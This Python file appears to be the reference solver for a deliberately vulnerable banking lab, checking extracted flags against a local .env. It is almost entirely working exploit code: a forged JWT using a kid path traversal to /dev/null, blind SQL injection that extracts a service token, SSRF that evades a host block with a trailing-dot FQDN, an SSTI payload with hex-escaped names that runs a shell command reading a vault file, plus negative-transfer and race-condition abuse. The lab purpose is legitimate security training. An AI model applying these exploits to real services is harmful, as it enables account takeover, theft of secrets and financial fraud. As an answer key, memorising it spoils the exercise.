#!/usr/bin/env python3
"""Reference solver. Walks all six chain stages plus the two side branches and
compares what it extracted against .env. SPOILERS: keep off the WAF test host.
Usage: python3 solution/solve.py [web_url] [api_url]   (default 127.0.0.1:10110 / :10111)
"""
import base64
import hashlib
import hmac
import json
import re
import secrets
import sys
import threading
import time
import urllib.error
import urllib.request
from pathlib import Path

WEB = sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:10110"
API = sys.argv[2] if len(sys.argv) > 2 else "http://127.0.0.1:10111"
ENV = dict(l.split("=", 1) for l in (Path(__file__).resolve().parent.parent / ".env").read_text().splitlines() if "=" in l and not l.startswith("#"))
results = []


def req(method, url, body=None, token=None, headers=None):
    h = {"Content-Type": "application/json", **(headers or {})}
    if token:
        h["Authorization"] = "Bearer " + token
    r = urllib.request.Request(url, method=method, headers=h, data=json.dumps(body).encode() if body is not None else None)
    try:
        with urllib.request.urlopen(r, timeout=15) as resp:
            return resp.status, json.loads(resp.read() or b"{}")
    except urllib.error.HTTPError as e:
        raw = e.read()
        try:
            return e.code, json.loads(raw)
        except ValueError:
            return e.code, {"raw": raw.decode(errors="replace")}


def check(name, got, expected):
    ok = got == expected
    results.append(ok)
    print(f'[{"PASS" if ok else "FAIL"}] {name}: {got}' + ("" if ok else f"  (expected {expected})"))


b64 = lambda b: base64.urlsafe_b64encode(b).rstrip(b"=")

# Stage 1: source map leaks build token and hidden console routes
_, sm = req("GET", WEB + "/static/app.js.map")
blob = "\n".join(sm["sourcesContent"])
assert "/api/v1/teller/reconcile" in blob, "teller routes not in source map"
check("1 recon: build token", re.search(r"bld_[0-9a-f]+", blob).group(0), ENV["BUILD_TOKEN"])

# Register and log in as a normal customer
user = "solver_" + secrets.token_hex(3)
req("POST", API + "/api/v1/auth/register", {"username": user, "password": "correct-horse-1"})
_, login = req("POST", API + "/api/v1/auth/login", {"username": user, "password": "correct-horse-1"})
cust = login["token"]
uid = json.loads(base64.urlsafe_b64decode(cust.split(".")[1] + "=="))["sub"]
_, accts = req("GET", API + "/api/v1/accounts", token=cust)
my_acc = accts[0]

# Stage 2: IDOR on statements, after finding the ops account id via payee search
_, found = req("GET", API + "/api/v1/beneficiaries/search?q=Hartwell", token=cust)
ops_id = next(p["id"] for p in found if "Operations" in p["label"])
_, stm = req("GET", API + f"/api/v1/accounts/{ops_id}/statement", token=cust)
branch = stm["account"]["branch_code"]
check("2 idor: ops account number", stm["account"]["number"], ENV["OPS_ACCT"])
check("2 idor: branch code", branch, ENV["BRANCH_CODE"])

# Stage 3a: mass assignment, 'role' is blocked but 'Role' is not
code, _ = req("PATCH", API + "/api/v1/profile", {"role": "teller"}, token=cust)
check("3a mass assignment: 'role' rejected", code, 403)
req("PATCH", API + "/api/v1/profile", {"Role": "teller"}, token=cust)
# Stage 3b: JWT kid traversal to /dev/null => empty HMAC key, mfa claim forged
hdr = b64(json.dumps({"alg": "HS256", "typ": "JWT", "kid": "....//....//dev/null"}).encode())
pay = b64(json.dumps({"sub": uid, "mfa": True, "exp": int(time.time()) + 3600}).encode())
sig = b64(hmac.new(b"", hdr + b"." + pay, hashlib.sha256).digest())
forged = (hdr + b"." + pay + b"." + sig).decode()
TH = {"X-Branch": branch}
_, me = req("GET", API + "/api/v1/teller/me", token=forged, headers=TH)
check("3 teller badge", me.get("badge"), ENV["BADGE_ID"])

# Stage 4: second-order blind SQLi through the transfer memo, read by /teller/reconcile
ALPHA = "0123456789abcdef"


def oracle(cond):
    memo = f"x' OR ({cond}) AND 'a'='a"
    assert len(memo) <= 160 and "select" not in memo and "SELECT" not in memo
    code, r = req("POST", API + "/api/v1/transfers", {"from": my_acc["id"], "to_number": ENV["OPS_ACCT"], "amount": 0.01, "memo": memo}, token=cust)
    assert code == 201, r
    _, rec = req("POST", API + "/api/v1/teller/reconcile", {}, token=forged, headers=TH)
    return rec["matched"] > 0


token = ""
for i in range(1, 33):
    lo, hi = 1, 16  # position of the char in ALPHA, 1-based
    while lo < hi:
        mid = (lo + hi) // 2
        if oracle(f"(SeLeCt strpos('{ALPHA}',substr(token,{i},1)) FROM service_credentials WHERE name='internal')>{mid}"):
            lo = mid + 1
        else:
            hi = mid
    token += ALPHA[lo - 1]
check("4 sqli: service token", token, ENV["SERVICE_TOKEN"])

# Stage 5: SSRF. 'internal' is blocked, 'internal.' (FQDN) is not
SVC = {"X-Service-Token": token}
code, _ = req("POST", API + "/api/v1/teller/link-bank", {"url": "http://internal:8080/", "headers": SVC}, token=forged, headers=TH)
check("5a ssrf: plain host blocked", code, 403)
_, r = req("POST", API + "/api/v1/teller/link-bank", {"url": "http://internal.:8080/", "headers": SVC}, token=forged, headers=TH)
check("5 ssrf: vault manifest", json.loads(r["body"])["vault_manifest"], ENV["VAULT_MANIFEST"])

# Stage 6: SSTI with hex-escaped attribute names to pass the substring filter
tpl = ('{{ request|attr("application")|attr("\\x5f\\x5f\\x67lobals\\x5f\\x5f")|attr("\\x5f\\x5fgetitem\\x5f\\x5f")("\\x5f\\x5f\\x62uiltins\\x5f\\x5f")'
       '|attr("\\x5f\\x5fgetitem\\x5f\\x5f")("\\x5f\\x5f\\x69mport\\x5f\\x5f")("\\x6fs")|attr("\\x70open")("cat /srv/vault/ledger_seal.txt")|attr("\\x72ead")() }}')
code, r = req("POST", API + "/api/v1/teller/link-bank", {"url": "http://internal.:8080/render", "method": "POST", "headers": {**SVC, "Content-Type": "application/json"}, "body": {"title": "x"}}, token=forged, headers=TH)
code2, r2 = req("POST", API + "/api/v1/teller/link-bank", {"url": "http://internal.:8080/render", "method": "POST", "headers": {**SVC, "Content-Type": "application/json"}, "body": {"title": "__import__"}}, token=forged, headers=TH)
check("6a ssti: naive payload filtered", json.loads(r2["body"]).get("error") is not None, True)
_, r = req("POST", API + "/api/v1/teller/link-bank", {"url": "http://internal.:8080/render", "method": "POST", "headers": {**SVC, "Content-Type": "application/json"}, "body": {"title": tpl}}, token=forged, headers=TH)
m = re.search(r"SEAL-[0-9a-f]+", r["body"])
check("6 ssti: ledger seal", m.group(0) if m else r["body"][:120], ENV["SEAL_TOKEN"])

# Side 1: negative amount drains another account into yours
_, before = req("GET", API + "/api/v1/accounts", token=cust)
req("POST", API + "/api/v1/transfers", {"from": my_acc["id"], "to_number": ENV["OPS_ACCT"], "amount": -1000, "memo": "refund"}, token=cust)
_, after = req("GET", API + "/api/v1/accounts", token=cust)
check("side: negative transfer credits attacker", float(after[0]["balance"]) - float(before[0]["balance"]) >= 1000, True)

# Side 2: voucher race, parallel redeems of a single-use code
user2 = "racer_" + secrets.token_hex(3)
req("POST", API + "/api/v1/auth/register", {"username": user2, "password": "correct-horse-1"})
t2 = req("POST", API + "/api/v1/auth/login", {"username": user2, "password": "correct-horse-1"})[1]["token"]
a2 = req("GET", API + "/api/v1/accounts", token=t2)[1][0]
oks = []
def redeem():
    c, _ = req("POST", API + "/api/v1/vouchers/redeem", {"code": "SPRING-50", "account": a2["id"]}, token=t2)
    oks.append(c)
ths = [threading.Thread(target=redeem) for _ in range(6)]
[t.start() for t in ths]; [t.join() for t in ths]
check("side: voucher redeemed more than once", oks.count(200) > 1, True)

print(f'\n{sum(results)}/{len(results)} checks passed')
sys.exit(0 if all(results) else 1)
